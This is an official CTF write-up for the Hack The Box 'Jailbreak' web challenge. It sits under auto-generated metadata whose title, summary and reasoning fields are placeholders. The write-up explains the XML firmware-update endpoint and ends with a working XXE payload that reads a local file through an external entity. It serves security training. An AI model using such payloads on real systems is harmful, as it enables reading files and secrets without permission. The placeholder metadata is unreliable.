---
title: "[Synopsis](#synopsis)"
contest: "business-ctf-2024"
year: "2024"
difficulty: "medium"
vuln_type: "web_xxe"
attack_chain: "xml"
key_payload: "|"
one_liner: "[Synopsis](#synopsis)"
lesson: "|"
quality: "medium"
full_path: "business-ctf-2024-[Synopsis](#synopsis).full.md"
meta_path: "business-ctf-2024-[Synopsis](#synopsis).meta.md"
images_removed: true
images_removed_count: 3
schema_version: "v3.1.0-GitHub-Import"
summary: "[Synopsis](#synopsis)"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 1
images_count: 3
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hackthebox/business-ctf-2024/blob/main/web/[Very Easy] Jailbreak/README.md"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（business-ctf-2024）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: business-ctf-2024"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# [Synopsis](#synopsis)

![img](https://github.com/hackthebox/writeup-templates/raw/master/challenge/assets/images/banner.png)

<img src="https://github.com/hackthebox/writeup-templates/raw/master/challenge/assets/images/htb.png" style="margin-left: 20px; zoom: 80%;" align=left />        <font size="10">Jailbreak</font>

9<sup>th</sup> May 2024 / D24.xx.xx

​Prepared By: makelaris

​Challenge Author(s): makelaris

​Difficulty: <font color=green>Very Easy</font>

​Classification: Official

# [Synopsis](#synopsis)

- XXE

## Description

* The crew secures an experimental Pip-Boy from a black market merchant, recognizing its potential to unlock the heavily guarded bunker of Vault 79. Back at their hideout, the hackers and engineers collaborate to jailbreak the device, working meticulously to bypass its sophisticated biometric locks. Using custom firmware and a series of precise modifications, can you bring the device to full operational status in order to pair it with the vault door's access port? The flag is located in /flag.txt

## Skills Required
* Understanding of HTTP request handling.
* Familiarity with XML documents structure.

## Skills Learned
* Performing XML external entity (XXE) injection.


## Application overview
![img](./assets/overview.png)

When we visit the site we're greeted with an application handling firmware updates. This application accepts XML data over POST requests and processes them to initiate supposed firmware updates on a satellite system. 

Looking at the sample XML document, we can deduce that the extracted `Version` value from the XML input is used to construct a response message, so as the name of the challenge suggest let's use some common XXE payloads using the XML structure provided.

![img](./assets/version.png)
 
Using the following payload we get the flag.

```xml
<!DOCTYPE root [
<!ENTITY xxe SYSTEM "file:///flag">
]>
<FirmwareUpdateConfig>
    <Firmware>
        <Version>&xxe;</Version>
    </Firmware>
</FirmwareUpdateConfig>
```
